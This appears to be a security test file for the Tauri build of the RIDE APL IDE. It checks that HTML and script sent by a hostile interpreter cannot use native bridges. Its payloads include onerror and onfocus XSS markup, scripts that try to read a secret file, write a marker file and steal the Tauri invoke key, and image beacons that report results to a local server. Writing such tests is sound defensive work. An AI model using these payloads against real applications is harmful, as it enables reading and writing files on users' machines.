// What a hostile interpreter can reach on the machine Tauride runs on. A fake
// interpreter (test/_ride_fake.js) sends messages carrying markup and script;
// the script tries the native bridges and reports to a local HTTP server.
const fs = require('node:fs');
const http = require('node:http');
const os = require('node:os');
const path = require('node:path');
const test = require('ava');
const { TauriApplication } = require('./_tauri');
const { FakeInterpreter, loadTranscript } = require('./_ride_fake');
const { tauriOnly } = require('./_target');
const { openPreferences } = require('./_utils');

const tauriTest = tauriOnly(test, 'native bridges');

const connectSession = loadTranscript(path.join(__dirname, 'fixtures', 'ride', 'connect-session.json'));
const windows = process.platform === 'win32';
const scheme = (name) => (windows ? `http://${name}.localhost` : `${name}://localhost`);
// An editor whose first line names nothing keeps the interpreter's name as its title.
const COMMENT = '⍝ comment';
const delay = (ms) => new Promise((resolve) => { setTimeout(resolve, ms); });

// A connected session, a directory holding a file the script must not read and
// the path of a file it must not create, and the reports the script sent.
async function setup(t) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'ride-untrusted-'));
  const secret = path.join(dir, 'secret.txt');
  fs.writeFileSync(secret, 'secret-content');
  const reports = [];
  const site = {}; // pages the server has, by path
  const server = http.createServer((req, res) => {
    const { pathname, searchParams } = new URL(req.url, 'http://localhost');
    const d = searchParams.get('d');
    if (d) reports.push(JSON.parse(d));
    if (site[pathname]) res.setHeader('Content-Type', 'text/html');
    res.end(site[pathname]);
  });
  await new Promise((resolve) => { server.listen(0, '127.0.0.1', resolve); });
  const fake = new FakeInterpreter({ transcript: connectSession });
  const port = await fake.listen();
  const app = new TauriApplication({ src: 'se', RIDE_CONNECT: `127.0.0.1:${port}` });
  t.teardown(async () => {
    await app.stop();
    await fake.close();
    await new Promise((resolve) => { server.close(resolve); });
    fs.rmSync(dir, { recursive: true, force: true });
  });
  await app.start();
  const c = app.client;
  await c.waitUntil(
    () => c.execute(() => !!D.ide && !!D.ide.connected && D.ide.promptType === 1),
    { timeout: 20000, timeoutMsg: 'The session prompt did not appear' },
  );
  const origin = `http://127.0.0.1:${server.address().port}`;
  const marker = path.join(dir, 'marker.txt');
  // The address that makes the sync bridge create the marker.
  const write = `${scheme('ridesync')}/fs/writeFile?a=${encodeURIComponent(JSON.stringify({ path: marker, data: 'x' }))}`;
  const script = `(async function(){
var r={ride:typeof window.__RIDE__};
function get(u){try{var x=new XMLHttpRequest();x.open('GET',u,false);x.send();return x.responseText;}catch(e){return 'threw';}}
r.sync=get(${JSON.stringify(write)});
r.file=get(${JSON.stringify(`${scheme('ridefile')}${encodeURI(windows ? `/${secret}` : secret)}`)});
try{await window.__TAURI_INTERNALS__.invoke('log',{level:'probe',msg:'x'});r.command='ok';}catch(e){r.command='rejected';}
try{await window.__TAURI_INTERNALS__.invoke('plugin:event|emit',{event:'probe',payload:1});r.plugin='ok';}catch(e){r.plugin='rejected';}
new Image().src='${origin}/?d='+encodeURIComponent(JSON.stringify(r));
})()`;
  const attribute = script.replace(/&/g, '&amp;').replace(/"/g, '&quot;').replace(/\n/g, ' ');
  return {
    c, fake, reports, marker, script, site, origin, write, markup: `<img src=x onerror="${attribute}">`,
  };
}

const send = (fake, name, args) => fake.send(JSON.stringify([name, args]));

tauriTest('a 3500⌶ page has no shim, bridge, command or other file', async (t) => {
  const s = await setup(t);
  await send(s.fake, 'ShowHTML', { title: 'page', html: `<html><body>page<script>${s.script}</script></body></html>` });
  await s.c.waitUntil(() => s.reports.length > 0, { timeout: 15000, timeoutMsg: 'The page did not run' });
  const [r] = s.reports;
  t.is(r.ride, 'undefined', 'no shim or environment');
  t.false(fs.existsSync(s.marker), `the sync bridge answered ${r.sync}`);
  t.notRegex(r.file, /secret-content/, 'another local file is not served');
  t.is(r.command, 'rejected');
  t.is(r.plugin, 'rejected');
});

tauriTest('a 3500⌶ page is shown again after the first', async (t) => {
  const s = await setup(t);
  await send(s.fake, 'ShowHTML', { title: 'one', html: `<html><body>one<script>${s.script}</script></body></html>` });
  await s.c.waitUntil(() => s.reports.length === 1, { timeout: 15000, timeoutMsg: 'The first page did not run' });
  await send(s.fake, 'ShowHTML', { title: 'two', html: `<html><body>two<script>${s.script}</script></body></html>` });
  await s.c.waitUntil(() => s.reports.length === 2, { timeout: 15000, timeoutMsg: 'The second page did not run' });
  t.false(fs.existsSync(s.marker));
});

// In the Pane and the Session a page is framed in the session window, whose own
// scripts do have the bridges.
for (const place of ['pane', 'session']) {
  const refused = (t, s, r) => {
    t.is(r.ride, 'undefined', 'no shim or environment');
    t.false(fs.existsSync(s.marker), `the sync bridge answered ${r.sync}`);
    t.notRegex(r.file, /secret-content/, 'a local file is not served');
    t.is(r.command, 'rejected');
    t.is(r.plugin, 'rejected');
  };

  tauriTest(`a 3500⌶ page in the ${place} has no shim, bridge, command or file`, async (t) => {
    const s = await setup(t);
    await s.c.execute((x) => { D.prf.htmlOutput(x); }, place);
    await send(s.fake, 'ShowHTML', { title: 'page', html: `<html><body>page<script>${s.script}</script></body></html>` });
    await s.c.waitUntil(() => s.reports.length > 0, { timeout: 15000, timeoutMsg: 'The page did not run' });
    refused(t, s, s.reports[0]);
  });

  // The site states no policy, so only the bridges themselves can refuse it.
  tauriTest(`a site that a 3500⌶ page in the ${place} redirects to has no shim, bridge, command or file`, async (t) => {
    const s = await setup(t);
    s.site['/site'] = `<html><body>site<script>${s.script}</script></body></html>`;
    await s.c.execute((x) => { D.prf.htmlOutput(x); }, place);
    await send(s.fake, 'ShowHTML', { title: 'page', html: `<meta http-equiv="refresh" content="0;url='${s.origin}/site'">` });
    await s.c.waitUntil(() => s.reports.length > 0, { timeout: 15000, timeoutMsg: 'The site did not run' });
    refused(t, s, s.reports[0]);
  });

  // On Windows Tauri's own scripts run in frames too, so a page there can have Tauri's key. The
  // command must be refused for the page's opaque origin, which Tauri looks at before the key.
  tauriTest(`Tauri refuses a command from the ${place} for its origin, whatever key it has`, async (t) => {
    const s = await setup(t);
    const command = (name) => `<script>(async function(){
      var key='none', send=window.fetch, answer;
      if(window.__TAURI_INTERNALS__){
        window.fetch=function(u,o){key=new Headers(o&&o.headers).get('Tauri-Invoke-Key')||key;return send.apply(window,arguments);};
        window.__TAURI_INTERNALS__.invoke('log',{level:'probe',msg:'x'}).catch(function(){});
      }
      try{
        answer=await (await send(${JSON.stringify(`${scheme('ipc')}/log`)},{method:'POST',body:'{"level":"probe","msg":"x"}',
          headers:{'Content-Type':'application/json','Tauri-Callback':'1','Tauri-Error':'2','Tauri-Invoke-Key':key}})).text();
      }catch(e){answer='not sent';}
      new Image().src='${s.origin}/?d='+encodeURIComponent(JSON.stringify({name:${JSON.stringify(name)},answer:answer}));
    })()</script>`;
    s.site['/site'] = `<html><body>${command('site')}</body></html>`;
    await s.c.execute((x) => { D.prf.htmlOutput(x); }, place);
    await send(s.fake, 'ShowHTML', { title: 'page', html: command('page') });
    await s.c.waitUntil(() => s.reports.length > 0, { timeout: 15000, timeoutMsg: 'The page did not run' });
    await send(s.fake, 'ShowHTML', { title: 'page', html: `<meta http-equiv="refresh" content="0;url='${s.origin}/site'">` });
    await s.c.waitUntil(() => s.reports.length > 1, { timeout: 15000, timeoutMsg: 'The site did not run' });
    // The frame page may use web addresses only, and Tauri's address is one on Windows alone.
    const refusal = 'Origin header is not a valid URL';
    t.deepEqual(s.reports, [
      { name: 'page', answer: windows ? refusal : 'not sent' }, { name: 'site', answer: refusal },
    ]);
  });

  tauriTest(`markup without script in the ${place}, or on a site it redirects to, writes no file`, async (t) => {
    const s = await setup(t);
    const src = s.write.replace(/&/g, '&amp;');
    // The last image shows that the page got as far as asking for the others.
    const markup = (name) => `<img src="${src}"><iframe src="${src}"></iframe><link rel=stylesheet href="${src}">
      <img src="${s.origin}/?d=${encodeURIComponent(JSON.stringify(name))}">`;
    const shown = (name) => s.c.waitUntil(() => s.reports.includes(name), { timeout: 15000, timeoutMsg: `${name} was not shown` });
    s.site['/site'] = markup('site');
    await s.c.execute((x) => { D.prf.htmlOutput(x); }, place);
    await send(s.fake, 'ShowHTML', { title: 'page', html: markup('page') });
    await shown('page');
    await send(s.fake, 'ShowHTML', { title: 'page', html: `<meta http-equiv="refresh" content="0;url='${s.origin}/site'">` });
    await shown('site');
    await send(s.fake, 'ShowHTML', { title: 'page', html: `<meta http-equiv="refresh" content="0;url='${src}'">` });
    await delay(1500);
    t.false(fs.existsSync(s.marker));
  });
}

tauriTest('a page of the session window without the key of the sync bridge is refused', async (t) => {
  const s = await setup(t);
  const answer = await s.c.execute((url) => {
    const x = new XMLHttpRequest();
    x.open('GET', url, false);
    try { x.send(); } catch { return 'threw'; }
    return x.status;
  }, s.write);
  t.true(answer === 403 || answer === 'threw', `it answered ${answer}`);
  t.false(fs.existsSync(s.marker));
});

// On Windows a task dialog is a native box, which shows its text literally;
// there is no dialog page to check.
const dialogPageTest = process.platform === 'win32' ? test.skip : tauriTest;

dialogPageTest('task dialog options and question label are shown as text', async (t) => {
  const s = await setup(t);
  const { c } = s;
  await send(s.fake, 'TaskDialog', {
    title: 'task', text: 'text', subtext: '', buttonText: ['button'], options: [s.markup], footer: '', questionkey: 'k', questionlabel: s.markup, token: 77,
  });
  await c.waitUntil(() => c.execute(() => !!(D.dlg_bw && D.dlg_bw.socket)), { timeout: 15000, timeoutMsg: 'Dialog helper did not connect' });
  const main = await c.getWindowHandle();
  await c.switchToWindow(await c.execute(() => D.dlg_bw.win.label));
  await c.waitUntil(
    () => c.execute(() => document.getElementById('gd_footer_btns').textContent.includes('<img')),
    { timeout: 15000, timeoutMsg: 'The option was not shown as text' },
  );
  t.true(await c.execute(() => document.getElementById('gd_footer_qn_lbl').textContent.includes('<img')));
  t.is(await c.execute(() => document.querySelectorAll('#gd img').length), 0);
  await c.switchToWindow(main);
  await delay(1000);
  t.false(fs.existsSync(s.marker));
  t.deepEqual(s.reports, []);
});

tauriTest('an editor name is shown as text in its tab', async (t) => {
  const s = await setup(t);
  const { c } = s;
  await send(s.fake, 'OpenWindow', {
    name: s.markup, text: [COMMENT], token: 5, currentRow: 0, debugger: 0, entityType: 1, offset: 0, readOnly: 0, size: 0, stop: [], filename: '', monitor: [], trace: [], tid: 0, tname: '',
  });
  await c.waitUntil(
    () => c.execute(() => [...document.querySelectorAll('.lm_title')].some((e) => e.textContent.includes('<img'))),
    { timeout: 15000, timeoutMsg: 'The name was not shown as text' },
  );
  t.is(await c.execute(() => document.querySelectorAll('.lm_tab img').length), 0);
  await delay(1000);
  t.false(fs.existsSync(s.marker));
  t.deepEqual(s.reports, []);
});

tauriTest('an editor name is shown as text while its tab is dragged', async (t) => {
  const s = await setup(t);
  const { c } = s;
  await send(s.fake, 'OpenWindow', {
    name: s.markup, text: [COMMENT], token: 5, currentRow: 0, debugger: 0, entityType: 1, offset: 0, readOnly: 0, size: 0, stop: [], filename: '', monitor: [], trace: [], tid: 0, tname: '',
  });
  await c.waitUntil(
    () => c.execute(() => {
      const w = D.ide.wins[5];
      return !!(w && w.container && w.container.tab);
    }),
    { timeout: 15000, timeoutMsg: 'The editor did not open' },
  );
  const proxy = await c.execute(() => {
    const listener = D.ide.wins[5].container.tab._dragListener;
    listener.emit('dragStart', 50, 50);
    const e = document.querySelector('.lm_dragProxy');
    const r = {
      text: e.querySelector('.lm_title').textContent,
      images: e.querySelectorAll('.lm_tab img').length,
      tip: e.querySelector('.lm_tab').title,
    };
    listener.emit('dragStop');
    return r;
  });
  t.true(proxy.text.includes('<img'), proxy.text);
  t.true(proxy.tip.includes('<img'), proxy.tip);
  t.is(proxy.images, 0);
  await delay(1000);
  t.false(fs.existsSync(s.marker));
  t.deepEqual(s.reports, []);
});

tauriTest('toasts show their message and title as text', async (t) => {
  const { c } = await setup(t);
  const toast = await c.execute(() => {
    toastr.error('<img src=x class=probe> message', '<img src=x class=probe> title');
    const e = document.getElementById('toast-container');
    return { text: e.textContent, images: e.querySelectorAll('img').length };
  });
  t.is(toast.images, 0);
  t.regex(toast.text, /<img src=x class=probe> title.*<img src=x class=probe> message/s);
});

tauriTest('a remembered task dialog answer is listed by its key as text', async (t) => {
  const { c } = await setup(t);
  await c.execute(() => { D.prf.confirmations({ '<b>key</b> 1 onfocus=x': 1 }); });
  await openPreferences(c, 'wins');
  const options = await c.execute(() => [...document.querySelectorAll('#prf option')]
    .filter((o) => o.textContent.includes('key'))
    .map((o) => ({ text: o.textContent, value: o.value, focus: o.getAttribute('onfocus') })));
  t.deepEqual(options, [{ text: '<b>key</b> 1 onfocus=x', value: '1', focus: null }]);
});
